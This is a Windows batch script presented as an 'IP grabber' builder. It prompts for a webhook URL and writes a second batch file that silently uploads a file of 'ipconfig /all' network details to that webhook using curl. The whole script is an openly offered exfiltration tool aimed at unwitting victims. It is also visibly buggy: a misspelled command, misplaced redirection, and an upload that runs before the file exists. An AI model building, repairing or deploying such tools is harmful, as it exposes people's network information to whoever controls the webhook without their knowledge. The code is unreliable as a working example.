@echo off
chcp 65001 >nul

titel Grabber made by dev massengeschmack
color 2

:menu

cls
echo.
echo ██████  ██████   █████  ██████  ██████  ███████ ██████  
echo ██       ██   ██ ██   ██ ██   ██ ██   ██ ██      ██   ██ 
echo ██   ███ ██████  ███████ ██████  ██████  █████   ██████  
echo ██    ██ ██   ██ ██   ██ ██   ██ ██   ██ ██      ██   ██ 
echo  ██████  ██   ██ ██   ██ ██████  ██████  ███████ ██   ██ 
echo made by dev massengeschmack
echo.
                                                         
 set /p choice=!       

 if '%choice%'=='1' goto grabber

                                                         
 :grabber
 cls  
echo ██ ███    ██ ███████  ██████       ██████  ██████   █████  ██████  ██████  ███████ ██████  
echo ██ ████   ██ ██      ██    ██     ██       ██   ██ ██   ██ ██   ██ ██   ██ ██      ██   ██ 
echo ██ ██ ██  ██ █████   ██    ██     ██   ███ ██████  ███████ ██████  ██████  █████   ██████  
echo ██ ██  ██ ██ ██      ██    ██     ██    ██ ██   ██ ██   ██ ██   ██ ██   ██ ██      ██   ██ 
echo ██ ██   ████ ██       ██████       ██████  ██   ██ ██   ██ ██████  ██████  ███████ ██   ██ 
echo.
set /p "webhook=Enter webhook URL: "

if "%webhook%"=="" (
  echo Webhook URL is required.
  pause
  goto menu
)


echo  Connection (treu) Making ip logger script/
timeout /t 5  >nul

echo @echo off > ip_grabber_exect.bat
echo curl --silent --output /dev/null -F 1=@"ip.txt" %webhook% >> ip_grabber_exect.bat
echo ipconfig /all > ip.txt >> ip_grabber_exect.bat

echo IP grabber script created succesfully 
pause
goto menu
